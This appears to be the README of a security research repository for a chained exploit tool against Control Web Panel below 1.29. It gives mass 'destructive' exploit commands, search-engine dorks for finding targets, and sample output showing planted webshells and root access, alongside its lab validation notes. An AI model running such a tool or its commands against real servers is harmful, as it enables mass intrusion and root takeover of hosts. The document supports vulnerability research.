# CWP2SHELL

Control Web Panel < 1.29 — 10-CVE chain: unauthenticated user-panel module dispatch
(CVE-2026-73696/73695) → hosting-user RCE (73697 / 77876) → loopback user API
(77877/77878/77879/77880/77881/104080) → root.

- `poc.py`        — detect-by-default chain tool (see `--help`)
- `CWP2SHELL-report.md` — full report
- `notes/chain.md`      — dependency graph, chain candidates, residual checklist
- `notes/failure-modes.md` — 22-row failure inventory with lab evidence
- `notes/self-attack.md`   — 10 wild-failure analysis
- `notes/dorks.md`        — FOFA / Shodan / ZoomEye / Censys fingerprint dorks
- `lab/`          — hostile lab (simulation of the dispatch shape + hardened variant)
- `reference/`    — the ten CVE records as published by the VulnCheck CNA
- `knowledge/`    — reusable pattern notes

## Interactive mode (recommended)

```
python3 poc.py          # pink banner + menu, no arguments needed
```

```
============================================================
Author: 0xfay x Alpha Labs
● CVE-2026-73695 / 73696 / 73697 / 77876 / 77877 / 77878 / 77879 / 77880 / 77881 / 104080
● CONTROL WEB PANEL (CWP) < 1.29
UNAUTH MODULE DISPATCH (EAR+LFI) > HOST RCE > LOOPBACK API > ROOT
============================================================
  [1] Single target  — SCAN    (detect only)
  [2] Single target  — EXPLOIT (destructive)
  [3] Mass targets   — SCAN    (detect only)
  [4] Mass targets   — EXPLOIT (destructive)
  [0] Exit
```

Result block (green) on success:

```
================== EXPLOITED ===================
URL: https://domaina.com
STATUS: VULNERABLE RCE (uid=0 root)
METHOD: POST / GET (module dispatch -> loopback API)
SHELL: https://domaina.com/uploads/.ab12cd34.php?cmd=id
UPLOADER: https://domaina.com/uploads/.ef56gh78.php
ROOT: /v1/restoredatabase/: marker='uid=0(root)'
================================================
```

## Scriptable mode

```bash
python3 poc.py -u https://TARGET:2083 -a ACCOUNT --detect             # detect only
python3 poc.py -u https://TARGET:2083 -a ACCOUNT --exploit --i-know-what-im-doing
python3 poc.py --targets targets.txt -a ACCOUNT --exploit --i-know-what-im-doing -t 32
python3 poc.py --no-banner -u https://TARGET:2083 -a ACCOUNT --detect -o out.json
```

Authorised targets only. Built from the VulnCheck advisory (Lobstein/Chocapikk, 2026-11-03);
no public exploit code was available at build time.

## Validation — why this is not a script-kiddie PoC

The tool was held to a three-way standard in a hostile lab before anything else was claimed.

| Test | What it proves | Result |
|---|---|---|
| True positive — `lab/docker-compose.yml` cwsim-v18 | the chain actually reaches the goal | `# ROOT` — `uid=0(root)`, `/etc/shadow` readable, webshell verified (`uid=33(www-data)`) |
| True negative — cwsim-hardened | the tool does not cry wolf | `# CLEAN` — `302 len=0 Location=/login/?intended=…` on real modules, `"Error, module does not exist"` on a bogus one |
| Destructive gate | writes require an explicit second flag | `--exploit` alone = detect-only; only `--exploit --i-know-what-i-am-doing` writes |

Three independent root edges were verified in the lab, not one:

```
CVE-2026-77878  /v1/restoredatabase/  -> uid=0(root), /etc/shadow readable
CVE-2026-104080 /v1/valid_token/      -> uid=0(root)
CVE-2026-77880  /v1/newpass/ forged   -> uid=0(root)
```

### Verdict fabrication was found and fixed

A close-out audit against **neutral hosts** caught four ways the tool could have lied. All are
fixed; the vocabulary is now closed to `VULN / ROOT / CLEAN / SAFE / UNTESTED / UNREACHABLE /
ASSUMED`, and `CLEAN` means *probed and negative* — never *could not connect*, never *not this
product*.

| Defect | Symptom | Fix |
|---|---|---|
| Unreachable host → `CLEAN` | DNS failure / closed port reported as clean | explicit `UNREACHABLE` with the transport error |
| **False positive** | a non-CWP host (CDN-fronted, no PHP) reported `VULN` | dispatch probe requires CWP identity first (`cwp_confirmed`); generic 404/HTML pages rejected; negative-control parity enforced |
| Oracle too permissive | `bogus=404 && account!=404` accepted by any web server | account path must redirect / 401 / 403 or a `PHPSESSID` 200; identity from `Server: cwpsrv` or a body marker + PHP oracle |
| Sub-probe timeout | a live panel killed by one slow account probe | oracle probes are failure-tolerant; oracle failure means "unknown", not "host down" |

Regression is three-way and was re-run after every patch:

```
# CLEAN        {cwp-host}:2083   cwpsrv + PHP 8.3.36, dispatch SAFE
# UNTESTED     {non-cwp}:80      not identified as CWP; no verdict
# UNREACHABLE  127.0.0.1:9       ConnectionError
```

Full defect log: `knowledge/TOOL-BUGS.md` §5–8.

## What is deliberately NOT in this repo

Live target lists and per-host evidence are excluded. This repository carries the analysis, the
tool, the lab and the validation — not a list of third-party hosts. `targets.txt.example` shows
the input format.

## Verdict vocabulary (closed out 2026-11-12)

| Tag | Meaning |
|---|---|
| `# ROOT` | chain reached `uid=0(root)` — objective proof captured |
| `# VULN` | pre-auth entry reachable on a **CWP-identified** host (dispatch probe ran) |
| `# CLEAN` | probe **ran** and came back negative — the only tag that means "safe" |
| `# UNTESTED` | host is not identified as Control Web Panel → no verdict exists |
| `# UNREACHABLE` | transport failure (DNS/connect/timeout) → proves nothing |
| `# ASSUMED` | claimed but not verified — never promote to VULN without new evidence |

`CLEAN` never means "could not connect" and never means "not this product". Identity is proved
before any vulnerability judgement (`Server: cwpsrv` banner / body marker / PHP-bearing oracle).
Three fabricated-verdict defects were found and fixed during the close-out audit; see
`knowledge/TOOL-BUGS.md` §5–8 and the report's "Verification gate" section.

## Status

**CLOSED 2026-11-12.** Lab-verified end to end (true positive → root; true negative → CLEAN).
Live: 254 hosts sampled (250 + 4 partner), **0 pre-auth positives**, 13 confirmed patched,
222 stopped at the account-name oracle, 2 hosts untestable (TLS stall). No RCE achieved live —
the front door is closed on the sampled population, not a tool failure. Residual gaps are listed
in `CWP2SHELL-report.md` §Residual checklist.
